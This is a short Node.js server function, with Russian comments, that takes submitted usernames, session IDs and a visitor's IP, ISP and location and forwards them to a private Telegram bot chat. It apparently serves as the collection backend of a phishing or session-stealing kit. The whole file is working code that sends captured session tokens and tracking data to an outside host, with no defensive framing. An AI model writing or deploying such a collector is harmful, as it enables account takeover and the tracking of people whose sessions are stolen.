const fetch = require('node-fetch');
const FormData = require('form-data');
const fs = require('fs');  // Для временного файла Blob в Node.js

module.exports = async (req, res) => {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Only POST allowed' });
  }

  try {
    const { username, sessionId, lang, locationData = {} } = req.body;

    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (!BOT_TOKEN || !CHAT_ID) {
      return res.status(500).json({ error: 'Server config missing' });
    }

    let message = `🎯 New Submission (${lang || 'en'})\n\n` +
                  `👤 Username: ${username || 'Unknown'}\n` +
                  `🔑 Session ID: ${sessionId || 'Unknown'}\n\n` +
                  `📍 Location Info:\n` +
                  `${locationData.flag || '🏳️'} Country: ${locationData.country || 'Unknown'}\n` +
                  `🏙️ City: ${locationData.city || 'Unknown'}, ${locationData.region || 'Unknown'}\n` +
                  `🌐 IP: ${locationData.ip || 'Unknown'}\n` +
                  `🔌 ISP: ${locationData.isp || 'Unknown'}`;

    if (message.length > 4000) {
      // Создаём временный txt-файл для Blob
      const tempFilePath = `/tmp/submission_${Date.now()}.txt`;
      fs.writeFileSync(tempFilePath, message, 'utf8');

      const formData = new FormData();
      formData.append('chat_id', CHAT_ID);
      formData.append('document', fs.createReadStream(tempFilePath));
      formData.append('caption', `${locationData.flag || '🏳️'} New Submission\n👤 ${username}\n🌐 ${locationData.ip || 'Unknown'} (${locationData.country || 'Unknown'})`);

      const tgResponse = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendDocument`, {
        method: 'POST',
        body: formData
      });

      // Удаляем временный файл
      fs.unlinkSync(tempFilePath);

      if (!tgResponse.ok) throw new Error(`TG sendDocument failed: ${tgResponse.status}`);
    } else {
      const tgResponse = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: CHAT_ID, text: message })
      });
      if (!tgResponse.ok) throw new Error(`TG sendMessage failed: ${tgResponse.status}`);
    }

    return res.status(200).json({ success: true, message: 'Sent to TG!' });
  } catch (error) {
    console.error('Error:', error);
    return res.status(500).json({ success: false, error: error.message });
  }
};
